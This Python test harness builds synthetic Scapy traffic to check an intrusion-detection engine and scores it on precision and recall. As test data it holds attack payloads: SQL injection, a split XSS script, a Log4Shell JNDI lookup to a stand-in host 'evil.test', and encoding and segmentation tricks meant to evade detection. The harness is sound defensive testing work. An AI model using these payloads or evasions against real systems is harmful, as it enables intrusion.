"""Synthetic Scapy traffic for exercising the real DPI engine pipeline."""

from contextlib import contextmanager
from dataclasses import dataclass
import time

from scapy.all import Ether, IP, TCP, UDP

from flow_tracker import FlowTable
from packet_parser import parse_frame


TCP_FIN = 0x01
TCP_SYN = 0x02
TCP_ACK = 0x10
TCP_PSH = 0x08


@dataclass
class Scenario:
    id: str
    title: str
    description: str
    expected_sig_ids: list
    expected_verdict: str
    trace_payload: str = ""


SCENARIOS = [
    Scenario("benign", "Benign baseline", "Normal HTTP and FTP traffic show no false-positive signatures.", [], "Unflagged / Forwarded"),
    Scenario("sqli", "SQL injection", "A realistic HTTP request matches the SQL union-select signature.", ["SIG-SQLI-001"], "Matched / Forwarded"),
    Scenario("normalization", "Normalization evasion", "Percent and plus encodings are normalized into the same SQL signature.", ["SIG-SQLI-001"], "Matched / Forwarded"),
    Scenario("xss_split", "Cross-packet XSS", "The XSS signature is split across packets and retains DFA state in the flow.", ["SIG-XSS-001"], "Matched / Prevention drops"),
    Scenario("every_split", "Split at every byte offset", "Every internal split of a SQL union-select signature is inspected independently.", ["SIG-SQLI-001"], "N/N splits detected"),
    Scenario("out_of_order", "Out-of-order segments", "TCP segment 2 arrives before segment 1 and is detected after reordering.", ["SIG-SQLI-001"], "Matched / Forwarded"),
    Scenario("overlap_retransmission", "Overlapping retransmission", "A first-wins overlap trim prevents duplicate alerting.", ["SIG-SQLI-001"], "Detected exactly once"),
    Scenario("percent_split", "Split percent escape", "A percent escape split as %2 + 0select is carried by the normalizer.", ["SIG-SQLI-001"], "Matched / Forwarded"),
    Scenario("multi_category", "Multi-category escalation", "Reconnaissance plus SQLi escalate High to Critical.", ["SIG-RECON-001", "SIG-SQLI-001"], "Critical"),
    Scenario("ftp_probe", "FTP credential probing", "Root and anonymous users plus FTP 530 produce credential-probing matches.", ["SIG-FTP-001", "SIG-FTP-002", "SIG-FTP-004"], "Matched / Forwarded"),
    Scenario("rce_c2", "Critical RCE / C2", "Log4Shell JNDI and plaintext C2 beacon signatures are detected together.", ["SIG-RCE-006", "SIG-C2-001"], "Critical"),
    Scenario("encrypted", "Encrypted traffic", "TLS-like bytes on port 443 are logged as uninspected and forwarded.", [], "Uninspected / Forwarded"),
    Scenario("midstream", "Mid-stream connection", "TCP data with no SYN handshake is forwarded as uninspected.", [], "Uninspected / Forwarded"),
    Scenario("detection_vs_prevention", "Detection vs Prevention", "The same SQLi flow alerts and forwards in Detection, and alerts and drops in Prevention.", ["SIG-SQLI-001"], "Detection forward / Prevention drop"),
]


def build_tcp_segment(src_ip, dst_ip, src_port, dst_port, seq, ack, flags, payload=b""):
    """Build one Ethernet IPv4/TCP frame without sending it on an interface."""
    return bytes(
        Ether(src="02:00:00:66:00:01", dst="02:00:00:66:00:02")
        / IP(src=src_ip, dst=dst_ip)
        / TCP(sport=src_port, dport=dst_port, seq=seq, ack=ack, flags=flags)
        / payload
    )


def build_udp_datagram(src_ip, dst_ip, src_port, dst_port, payload=b""):
    return bytes(
        Ether(src="02:00:00:66:00:01", dst="02:00:00:66:00:02")
        / IP(src=src_ip, dst=dst_ip)
        / UDP(sport=src_port, dport=dst_port)
        / payload
    )


def build_full_tcp_conversation(attacker_ip, victim_ip, source_port, destination_port,
                                client_segments=None, server_segments=None,
                                attacker_isn=1000, victim_isn=5000, timestamp=1.0):
    """
    Build SYN, SYN-ACK, ACK, payload segments, FINs, and FIN acknowledgements.
    client_segments/server_segments are lists of (payload, optional_sequence_offset).
    """
    client_segments = client_segments or []
    server_segments = server_segments or []
    packets = []
    t = timestamp
    client_next = attacker_isn + 1
    server_next = victim_isn + 1

    packets.append({"frame": build_tcp_segment(attacker_ip, victim_ip, source_port, destination_port,
                                               attacker_isn, 0, TCP_SYN),
                    "direction": "attacker_to_victim", "payload": b"", "seq": attacker_isn,
                    "kind": "SYN", "timestamp": t})
    t += 0.001
    packets.append({"frame": build_tcp_segment(victim_ip, attacker_ip, destination_port, source_port,
                                               victim_isn, attacker_isn + 1, TCP_SYN | TCP_ACK),
                    "direction": "victim_to_attacker", "payload": b"", "seq": victim_isn,
                    "kind": "SYN-ACK", "timestamp": t})
    t += 0.001
    packets.append({"frame": build_tcp_segment(attacker_ip, victim_ip, source_port, destination_port,
                                               attacker_isn + 1, victim_isn + 1, TCP_ACK),
                    "direction": "attacker_to_victim", "payload": b"", "seq": attacker_isn + 1,
                    "kind": "ACK", "timestamp": t})
    t += 0.001

    client_base = client_next
    client_ordered_end = client_base
    client_cursor = 0
    for item in client_segments:
        if isinstance(item, bytes):
            payload = item
            seq_offset = client_cursor
            client_cursor += len(payload)
        else:
            payload = item[0]
            seq_offset = item[1] if len(item) > 1 else 0
        seq = client_base + seq_offset
        packets.append({"frame": build_tcp_segment(attacker_ip, victim_ip, source_port, destination_port,
                                                   seq, server_next, TCP_ACK | TCP_PSH, payload),
                        "direction": "attacker_to_victim", "payload": payload, "seq": seq,
                        "kind": "DATA", "timestamp": t})
        t += 0.001
        if seq_offset >= 0:
            end = seq_offset + len(payload)
            client_ordered_end = max(client_ordered_end, client_base + end)

    server_base = server_next
    server_ordered_end = server_base
    server_cursor = 0
    for item in server_segments:
        if isinstance(item, bytes):
            payload = item
            seq_offset = server_cursor
            server_cursor += len(payload)
        else:
            payload = item[0]
            seq_offset = item[1] if len(item) > 1 else 0
        seq = server_base + seq_offset
        packets.append({"frame": build_tcp_segment(victim_ip, attacker_ip, destination_port, source_port,
                                                   seq, client_next, TCP_ACK | TCP_PSH, payload),
                        "direction": "victim_to_attacker", "payload": payload, "seq": seq,
                        "kind": "DATA", "timestamp": t})
        t += 0.001
        if seq_offset >= 0:
            end = seq_offset + len(payload)
            server_ordered_end = max(server_ordered_end, server_base + end)

    client_fin_seq = client_ordered_end
    server_fin_seq = server_ordered_end
    packets.append({"frame": build_tcp_segment(attacker_ip, victim_ip, source_port, destination_port,
                                               client_fin_seq, server_fin_seq, TCP_FIN | TCP_ACK),
                    "direction": "attacker_to_victim", "payload": b"", "seq": client_fin_seq,
                    "kind": "FIN", "timestamp": t})
    t += 0.001
    packets.append({"frame": build_tcp_segment(victim_ip, attacker_ip, destination_port, source_port,
                                               server_fin_seq, client_fin_seq + 1, TCP_FIN | TCP_ACK),
                    "direction": "victim_to_attacker", "payload": b"", "seq": server_fin_seq,
                    "kind": "FIN", "timestamp": t})
    t += 0.001
    packets.append({"frame": build_tcp_segment(attacker_ip, victim_ip, source_port, destination_port,
                                               client_fin_seq + 1, server_fin_seq + 1, TCP_ACK),
                    "direction": "attacker_to_victim", "payload": b"", "seq": client_fin_seq + 1,
                    "kind": "ACK", "timestamp": t})
    return packets


def reset_engine(engine):
    engine.recent_packets.clear()
    engine.alerts.clear()
    engine.event_logs.clear()
    engine.total_packets = 0
    engine.total_bytes = 0
    engine.inspected_plaintext_count = 0
    engine.uninspected_encrypted_count = 0
    engine.forwarded_not_inspected_count = 0
    engine.integrity_check_drops_count = 0
    engine.dropped_packets_count = 0
    engine.matched_packets_count = 0
    engine.l4_protocol_counts.clear()
    engine.l7_protocol_counts.clear()
    engine.source_ip_counts.clear()
    engine.dest_port_counts.clear()
    engine.category_counts.clear()
    engine.severity_counts.clear()
    engine.timeseries.clear()
    engine._latency_samples_us.clear()
    engine.flow_table = FlowTable(
        max_flows=engine.policy.max_flows,
        idle_timeout_sec=engine.policy.idle_timeout_sec,
        reorder_timeout_sec=engine.policy.reorder_timeout_sec,
        fail_closed=engine.policy.fail_closed,
        require_tcp_handshake=False,
    )


@contextmanager
def demo_policy(engine, mode):
    previous_policy = engine.get_policy_dict()
    previous_require_handshake = engine.flow_table.require_tcp_handshake
    engine.update_policy({
        "mode": mode,
        "drop_threshold": "Low",
        "validate_checksums": False,
    })
    engine.flow_table.require_tcp_handshake = True
    try:
        yield
    finally:
        engine.update_policy(previous_policy)
        engine.flow_table.require_tcp_handshake = previous_require_handshake


def _scenario_traffic(scenario_id, source_port, timestamp):
    attacker = "10.66.0.10"
    victim = "10.66.1.10"
    if scenario_id == "benign":
        return {
            "conversations": [
                build_full_tcp_conversation(attacker, victim, source_port, 80,
                    client_segments=[b"GET /index.html HTTP/1.1\r\nHost: victim.local\r\n\r\n"]),
                build_full_tcp_conversation(attacker, victim, source_port + 1, 21,
                    client_segments=[b"USER student\r\nPASS welcome123\r\n"]),
            ]
        }
    if scenario_id == "sqli" or scenario_id == "detection_vs_prevention":
        payload = b"GET /items?id=1 union select password from users HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[payload])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "normalization":
        variants = [
            b"GET /items?q=union%20select HTTP/1.1\r\nHost: victim.local\r\n\r\n",
            b"GET /items?q=union+select HTTP/1.1\r\nHost: victim.local\r\n\r\n",
            b"GET /items?q=UNION%20%20SELECT HTTP/1.1\r\nHost: victim.local\r\n\r\n",
        ]
        return {"conversations": [
            build_full_tcp_conversation(attacker, victim, source_port + i, 80,
                                        client_segments=[payload])
            for i, payload in enumerate(variants)
        ]}
    if scenario_id == "xss_split":
        payload = b"<script>alert(1)</script>"
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[
                                                                  b"GET /search?q=<scr",
                                                                  b"ipt>alert(1)</script> HTTP/1.1\r\n\r\n",
                                                              ])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "every_split":
        payload = b"union select"
        full = b"GET /items?q=" + payload + b" HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        conversations = []
        split_payloads = []
        for offset in range(1, len(full)):
            conversations.append(build_full_tcp_conversation(
                attacker, victim, source_port + offset, 80,
                client_segments=[full[:offset], full[offset:]]
            ))
            split_payloads.append(full)
        return {"conversations": conversations, "trace_payload": "union select",
                "split_payloads": split_payloads}
    if scenario_id == "out_of_order":
        payload = b"GET /items?q=union select HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        split = len(payload) // 2
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[
                                                                  (payload[split:], split),
                                                                  payload[:split],
                                                              ])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "overlap_retransmission":
        payload = b"GET /items?q=union select HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        split = 20
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[
                                                                  payload[:split],
                                                                  (payload[split:], split),
                                                                  (payload[1:12], 1),
                                                              ])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "percent_split":
        payload = b"GET /items?q=union%20select HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        cut = payload.find(b"%2") + 2
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[payload[:cut], payload[cut:]])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "multi_category":
        payload = b"GET /items?q=union select HTTP/1.1\r\nUser-Agent: sqlmap\r\nHost: victim.local\r\n\r\n"
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[payload])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "ftp_probe":
        payloads = [b"USER root\r\n", b"USER anonymous\r\n", b"530 Login incorrect\r\n"]
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 21,
                                                              client_segments=payloads)],
                "trace_payload": b"USER root\r\nUSER anonymous\r\n530 Login incorrect\r\n".decode("latin-1")}
    if scenario_id == "rce_c2":
        payload = b"GET /check?q=${jndi:ldap://evil.test/a}&beacon_id=abc123&cmd=whoami HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 80,
                                                              client_segments=[payload])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "encrypted":
        payload = b"\x16\x03\x01\x00\x4a\x01\x00\x00\x46\x03\x03encrypted-client-hello"
        return {"conversations": [build_full_tcp_conversation(attacker, victim, source_port, 443,
                                                              client_segments=[payload])],
                "trace_payload": payload.decode("latin-1")}
    if scenario_id == "midstream":
        payload = b"GET /items?q=union select HTTP/1.1\r\nHost: victim.local\r\n\r\n"
        frame = build_tcp_segment(attacker, victim, source_port, 80, 900001, 700001,
                                  TCP_ACK | TCP_PSH, payload)
        return {"conversations": [[{"frame": frame, "direction": "attacker_to_victim",
                                    "payload": payload, "seq": 900001, "kind": "MIDSTREAM DATA",
                                    "timestamp": timestamp}]],
                "trace_payload": payload.decode("latin-1")}
    raise ValueError("Unknown scenario")


def _flow_state(engine, src_ip, dst_ip, src_port, dst_port):
    needle = f"{src_ip}:{src_port}"
    for flow in engine.flow_table.snapshot_flows(limit=500):
        if flow["src"] == needle and flow["dst"].startswith(f"{dst_ip}:"):
            return flow
    return None


def run_scenario(engine, scenario_id, mode="Prevention", source_port_base=41000):
    if scenario_id not in {s.id for s in SCENARIOS}:
        raise ValueError("Unknown scenario")

    scenario = next(s for s in SCENARIOS if s.id == scenario_id)
    timestamp = time.time()
    traffic = _scenario_traffic(scenario_id, source_port_base, timestamp)
    packets_result = []
    matched_ids = set()
    matched_offsets = {}
    final_severity = "None"
    conn_ids = set()
    conversation_match_ids = []
    conversation_packet_verdicts = []

    conversation_runs = traffic["conversations"]
    run_modes = [mode] * len(conversation_runs)
    if scenario_id == "detection_vs_prevention":
        conversation_runs = [
            build_full_tcp_conversation(
                "10.66.0.10", "10.66.1.10", source_port_base, 80,
                client_segments=[b"GET /items?id=1 union select password from users HTTP/1.1\r\nHost: victim.local\r\n\r\n"]
            ),
            build_full_tcp_conversation(
                "10.66.0.10", "10.66.1.10", source_port_base + 1, 80,
                client_segments=[b"GET /items?id=1 union select password from users HTTP/1.1\r\nHost: victim.local\r\n\r\n"]
            ),
        ]
        run_modes = ["Detection", "Prevention"]
    elif scenario_id == "ftp_probe":
        run_modes = ["Detection"]

    for conversation_mode, conversation in zip(run_modes, conversation_runs):
        one_conversation_matched = set()
        one_conversation_verdicts = []
        with demo_policy(engine, conversation_mode):
            for packet in conversation:
                before_packet_alert_ids = {a["id"] for a in engine.alerts}
                forwarded = engine.process_raw_packet(
                    packet["frame"], packet["timestamp"], True, "demo0"
                )
                new_alerts = [a for a in engine.alerts if a["id"] not in before_packet_alert_ids
                              ]
                for alert in new_alerts:
                    matched_ids.add(alert["sig_id"])
                    one_conversation_matched.add(alert["sig_id"])
                    matched_offsets.setdefault(alert["sig_id"], alert["offset"])
                    final_severity = alert["running_severity"]
                    conn_ids.add(alert["conn_id"])

                src_port = packet["frame"][34] if False else None
                flow = None
                packet_payload = packet["payload"]
                if packet_payload:
                    # Find the directional flow using the frame's parsed addresses and ports.
                    parsed = parse_frame(
                        packet["frame"], packet["timestamp"], validate_checksums=False
                    )
                    flow = _flow_state(engine, parsed.src_ip, parsed.dst_ip, parsed.src_port, parsed.dst_port)

                packets_result.append({
                    "direction": packet["direction"],
                    "seq": packet["seq"],
                    "kind": packet["kind"],
                    "payload_preview": packet_payload[:160].decode("latin-1", errors="replace"),
                    "forwarded": bool(forwarded),
                    "dropped": not bool(forwarded),
                    "dfa_state": flow["dfa_state"] if flow else None,
                    "reorder_status": "",
                    "conn_id": flow["conn_id"] if flow else None,
                })
                if packet_payload:
                    one_conversation_verdicts.append({
                        "mode": conversation_mode,
                        "forwarded": bool(forwarded),
                        "dropped": not bool(forwarded),
                    })
                if flow:
                    conn_ids.add(flow["conn_id"])
        conversation_match_ids.append(sorted(one_conversation_matched))
        conversation_packet_verdicts.append(one_conversation_verdicts)

    return {
        "id": scenario.id,
        "title": scenario.title,
        "what_demonstrates": scenario.description,
        "expected_sig_ids": scenario.expected_sig_ids,
        "expected_verdict": scenario.expected_verdict,
        "trace_payload": traffic.get("trace_payload", scenario.trace_payload),
        "mode": mode,
        "packets": packets_result,
        "matched_signatures": [
            {"sig_id": sid, "offset": matched_offsets.get(sid)}
            for sid in sorted(matched_ids)
        ],
        "matched_sig_ids": sorted(matched_ids),
        "final_severity": final_severity,
        "conn_ids": sorted(conn_ids),
        "split_results": conversation_match_ids if scenario_id == "every_split" else None,
        "mode_outcomes": conversation_packet_verdicts if scenario_id == "detection_vs_prevention" else None,
    }


def evaluate_scenario_result(result):
    if result["id"] == "benign":
        return not result["matched_sig_ids"]
    if result["id"] in ("encrypted", "midstream"):
        return not result["matched_sig_ids"] and all(p["forwarded"] for p in result["packets"])
    if result["id"] == "detection_vs_prevention":
        outcomes = result["mode_outcomes"] or []
        detection_forwarded = any(v["mode"] == "Detection" and v["forwarded"]
                                  for group in outcomes for v in group)
        prevention_dropped = any(v["mode"] == "Prevention" and v["dropped"]
                                 for group in outcomes for v in group)
        return bool(result["matched_sig_ids"]) and detection_forwarded and prevention_dropped
    if result["id"] == "every_split":
        split_count = len([ids for ids in (result["split_results"] or []) if "SIG-SQLI-001" in ids])
        total_splits = len(result["split_results"] or [])
        result["split_count"] = f"{split_count}/{total_splits} splits detected"
        return total_splits > 0 and split_count == total_splits
    return bool(set(result["expected_sig_ids"]).issubset(set(result["matched_sig_ids"])))


def run_all(engine, mode="Prevention", reset=True):
    if reset:
        reset_engine(engine)
    results = []
    for index, scenario in enumerate(SCENARIOS):
        results.append(run_scenario(engine, scenario.id, mode=mode,
                                    source_port_base=41000 + index * 100))
    passed, failed = [], []
    for result in results:
        actual_ok = evaluate_scenario_result(result)
        result["status"] = "PASS" if actual_ok else "FAIL"
        (passed if actual_ok else failed).append(result["id"])

    benign_ids = {"benign"}
    uninspected_ids = {"encrypted", "midstream"}
    attack_results = [r for r in results if r["id"] not in benign_ids | uninspected_ids]
    tp = sum(1 for r in attack_results if r["status"] == "PASS"
             and set(r["expected_sig_ids"]).issubset(set(r["matched_sig_ids"])))
    fn = sum(1 for r in attack_results if r["status"] == "FAIL"
             or not set(r["expected_sig_ids"]).issubset(set(r["matched_sig_ids"])))
    fp = sum(1 for r in results if r["id"] in benign_ids and bool(r["matched_sig_ids"]))
    precision = tp / (tp + fp) if (tp + fp) else 0.0
    recall = tp / (tp + fn) if (tp + fn) else 0.0
    f1 = 2 * precision * recall / (precision + recall) if (precision + recall) else 0.0
    return {
        "results": results,
        "summary": {
            "passed": len(passed),
            "failed": len(failed),
            "total": len(results),
            "passed_ids": passed,
            "failed_ids": failed,
            "tp": tp,
            "fp": fp,
            "fn": fn,
            "precision": round(precision, 4),
            "recall": round(recall, 4),
            "f1": round(f1, 4),
            "detection_rate": round((tp / len(attack_results)) if attack_results else 0.0, 4),
            "false_positive_flows": fp,
        },
    }
